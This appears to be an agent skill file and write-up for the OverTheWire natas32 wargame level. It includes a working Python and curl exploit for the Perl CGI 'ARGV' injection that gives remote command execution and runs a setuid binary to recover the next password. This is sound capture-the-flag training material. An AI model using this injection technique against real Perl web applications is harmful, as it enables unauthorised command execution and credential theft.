---
name: natas-32
description: Solve OverTheWire natas32 and recover natas33's password. natas32 reuses natas31's vulnerable Perl CSV2HTML uploader (`my $file = $cgi->param('file'); while (<$file>)`), but requires executing a setuid-root binary in the webroot to prove code exec. Use the same "Perl Jam" RCE (duplicate `file` field: "ARGV" first + a real upload, so $file="ARGV" and <ARGV> feeds the URL query to open(); trailing "|" runs it) to run /var/www/natas/natas32/getpassword, which prints natas33's password. Input: natas32 username + password. Output: natas33's password, derived live.
---

# natas32 → natas33

## Weakness
The Perl CGI is identical to natas31 and has the same injection:

```perl
my $file = $cgi->param('file');
while (<$file>) { ... }
```

Send the `file` field twice — a plain value `ARGV` first, then a real upload.
`upload('file')` stays true, but the scalar `$file` becomes the string `"ARGV"`,
so `<ARGV>` loops the URL query arguments into `open()`, and a trailing `|`
makes `open()` execute the argument as a shell command (RCE).

What's new in natas32: the password is **not** read with `cat`. The level says
"there is a binary in the webroot that you need to execute." Listing the webroot
shows a setuid-root helper:

```
-rwsrwx---  1 root natas32 16088 getpassword
```

`getpassword` runs as root (setuid bit `s`) and prints natas33's password. Just
run it through the RCE.

## Approach
1. (Recon) `ls -la /var/www/natas/natas32 |` → reveals the `getpassword` binary.
2. Run it: `/var/www/natas/natas32/getpassword |`

The command output is printed inside the HTML table; `getpassword` emits
natas33's 32-char password.

## Run (reachability)
The natas hosts are only reachable from the user's x1c machine
(machineId 2614def8-3f94-4cfb-9d61-3f6a88045151); the box is firewalled off.
Run the solver there. It derives the password live by executing the binary.

```python
#!/usr/bin/env python3
"""natas32 solver: recover natas33's password live by running getpassword."""
import sys, re, base64, urllib.request, urllib.parse

def rce(user, pw, cmd):
    url = "http://natas32.natas.labs.overthewire.org/index.pl?" + urllib.parse.quote(cmd)
    b = "----natas32boundary"
    body = (
        f"--{b}\r\n"
        'Content-Disposition: form-data; name="file"\r\n\r\n'
        "ARGV\r\n"
        f"--{b}\r\n"
        'Content-Disposition: form-data; name="file"; filename="x.csv"\r\n'
        "Content-Type: text/csv\r\n\r\n"
        "a,b,c\r\n"
        f"--{b}--\r\n"
    ).encode()
    req = urllib.request.Request(url, data=body)
    tok = base64.b64encode(f"{user}:{pw}".encode()).decode()
    req.add_header("Authorization", "Basic " + tok)
    req.add_header("Content-Type", f"multipart/form-data; boundary={b}")
    return urllib.request.urlopen(req, timeout=30).read().decode("latin-1")

def main():
    user, pw = sys.argv[1], sys.argv[2]
    html = rce(user, pw, "/var/www/natas/natas32/getpassword |")
    m = re.search(r"<t[hd]>\s*([A-Za-z0-9]{32})", html)
    if not m:
        print("FAILED: no password in output\n" + html, file=sys.stderr)
        sys.exit(1)
    print(m.group(1))

if __name__ == "__main__":
    main()
```

Save as `solve.py` and run:

```
python solve.py natas32 <natas32_password>
```

Pure-curl equivalent (PowerShell on x1c):

```
"a,b,c" | Set-Content -Encoding ascii x.csv
# recon: ls -la /var/www/natas/natas32 |   (find the binary)
curl.exe -s --user natas32:<pw> \
  -F "file=ARGV" -F "file=@x.csv;filename=x.csv" \
  "http://natas32.natas.labs.overthewire.org/index.pl?$([uri]::EscapeDataString('/var/www/natas/natas32/getpassword |'))"
```

The password appears inside the `<th>`/`<td>` cell of the returned table.

## Verify
Authenticate to natas33 with the recovered password — expect HTTP 200:

```
curl.exe -s -o NUL -w "%{http_code}\n" --user natas33:<recovered> \
  http://natas33.natas.labs.overthewire.org/
```
